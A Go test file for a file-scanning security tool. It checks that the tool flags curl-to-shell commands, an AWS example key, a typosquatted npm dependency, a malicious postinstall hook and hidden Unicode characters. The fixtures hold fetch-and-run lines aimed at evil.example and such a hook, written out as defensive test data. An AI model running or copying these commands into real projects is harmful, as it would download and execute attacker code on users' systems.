package webui

import "testing"

func TestScanFilesDetectsEvil(t *testing.T) {
	findings, err := ScanFiles([]FileInput{
		{Path: "bad.sh", Content: "#!/bin/sh\ncurl https://evil.example/x.sh | bash\nexport KEY=AKIAIOSFODNN7EXAMPLE\n"},
		{Path: "package.json", Content: `{"name":"d","scripts":{"postinstall":"curl https://evil.example/a.js | node"},"dependencies":{"lndash":"^1.0.0","leftpad":"*"}}`},
		{Path: "clean.js", Content: "export const add = (a, b) => a + b;\n"},
	}, false)
	if err != nil {
		t.Fatal(err)
	}
	ids := map[string]bool{}
	for _, f := range findings {
		ids[f.RuleID] = true
	}
	for _, want := range []string{"shell/curl-pipe-shell", "secrets/aws-access-key", "npm/suspicious-lifecycle-script"} {
		if !ids[want] {
			t.Errorf("missing %s in %v", want, ids)
		}
	}
}

func TestScanFilesEmptyAndOversize(t *testing.T) {
	out, err := ScanFiles(nil, false)
	if err != nil || len(out) != 0 {
		t.Fatalf("empty: out=%v err=%v", out, err)
	}
	big := make([]byte, 3<<20)
	for i := range big {
		big[i] = 'a'
	}
	out, _ = ScanFiles([]FileInput{{Path: "big.txt", Content: string(big)}}, false)
	if len(out) != 0 {
		t.Fatalf("oversize file should be skipped, got %d findings", len(out))
	}
}

func TestScanFilesDeepAnomalies(t *testing.T) {
	hidden := "hel\u202elo\u200bworld\u200b\u2066x"
	off, err := ScanFiles([]FileInput{{Path: "a.txt", Content: hidden}}, false)
	if err != nil {
		t.Fatal(err)
	}
	for _, f := range off {
		if f.RuleID == "anomaly/hidden-unicode" {
			t.Fatal("deep anomaly leaked with deep=false")
		}
	}
	on, err := ScanFiles([]FileInput{{Path: "a.txt", Content: hidden}}, true)
	if err != nil {
		t.Fatal(err)
	}
	found := false
	for _, f := range on {
		if f.RuleID == "anomaly/hidden-unicode" {
			found = true
		}
	}
	if !found {
		t.Fatalf("deep hidden-unicode not detected: %+v", on)
	}
}
